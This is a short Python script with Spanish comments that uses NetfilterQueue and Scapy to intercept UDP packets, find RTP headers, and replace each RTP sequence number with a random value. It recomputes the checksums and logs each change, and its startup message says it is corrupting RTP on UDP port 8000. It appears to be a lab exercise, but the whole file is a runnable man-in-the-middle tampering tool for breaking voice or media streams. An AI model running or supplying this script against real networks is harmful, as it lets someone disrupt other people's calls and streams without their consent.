import random
from netfilterqueue import NetfilterQueue
from scapy.all import IP, UDP, Raw

contador = 0

def procesar(pkt):
    global contador
    scapy_pkt = IP(pkt.get_payload())
    if scapy_pkt.haslayer(UDP) and scapy_pkt.haslayer(Raw):
        raw_bytes = bytearray(scapy_pkt[Raw].load)
        # Cabecera RTP mínima = 12 bytes y versión RTP = 2
        if len(raw_bytes) >= 12 and (raw_bytes[0] >> 6) == 2:
            seq_orig = (raw_bytes[2] << 8) | raw_bytes[3]
            seq_nuevo = random.randint(0, 65535)
            raw_bytes[2] = (seq_nuevo >> 8) & 0xFF
            raw_bytes[3] = seq_nuevo & 0xFF
            scapy_pkt[Raw].load = bytes(raw_bytes)

            del scapy_pkt[IP].len
            del scapy_pkt[IP].chksum
            del scapy_pkt[UDP].len
            del scapy_pkt[UDP].chksum
            pkt.set_payload(bytes(scapy_pkt))

            contador += 1
            if contador <= 15 or contador % 100 == 0:
                print(f"[!] Paquete #{contador}: RTP Seq {seq_orig} -> {seq_nuevo}")
    pkt.accept()

nfq = NetfilterQueue()
nfq.bind(1, procesar)
print("Corrompiendo Sequence Number RTP en UDP 8000... (Ctrl+C para salir)")
try:
    nfq.run()
except KeyboardInterrupt:
    nfq.unbind()
